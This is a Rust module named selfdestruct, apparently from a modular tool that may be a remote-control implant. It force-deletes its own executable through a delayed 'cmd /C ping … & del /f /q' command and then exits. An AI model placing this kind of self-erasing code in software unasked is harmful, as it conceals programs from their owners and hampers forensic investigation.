// src/modules/selfdestruct.rs
use serde_json::{json, Value};
use std::process::Command;

pub fn run() -> Value {
    let exe = std::env::current_exe().unwrap_or_default();
    let exe_str = exe.to_string_lossy().to_string();
    let _ = Command::new("cmd")
        .args(["/C", &format!("ping 127.0.0.1 -n 3 > nul & del /f /q \"{}\"", exe_str)])
        .spawn();
    std::process::exit(0);
}
